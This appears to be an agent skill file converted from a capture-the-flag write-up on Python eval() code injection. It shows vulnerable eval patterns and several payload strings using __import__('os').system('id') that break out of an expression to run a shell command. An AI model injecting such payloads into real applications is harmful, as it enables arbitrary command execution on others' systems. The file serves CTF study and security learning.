---
id: challenge-python-eval-code-execution-de9f7f
name: python eval code execution
description: If the Python script allows us to input some value to the "text" variable, we can inject arbitrary code.
category: pwn
triggers: [python eval code execution, general, unknown, python, eval, code, execution]
tools: [python]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-exploit-notes-8991a80a535c
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# python eval code execution

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-8991a80a535c.json` (`TECH-57B11E875D06E267`)
**Source validation:** `imported`

## When to use

- python eval code execution
- general
- Unknown

## Steps

### 1. Investigation

If the Python script allows us to input some value to the "text" variable, we can inject arbitrary code.

```python
eval(text)
eval(f"5 + {num}")
```

### 2. Arbitrary Code Execution

Most of the time, we need to bypass another expression to execute our desired command. Documented artifact: __import__('os').system('id') ),__import__('os').system('id') '),__import__('os').system('id') },__import__('os').system('id') ),__import__('os').system('id')#

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
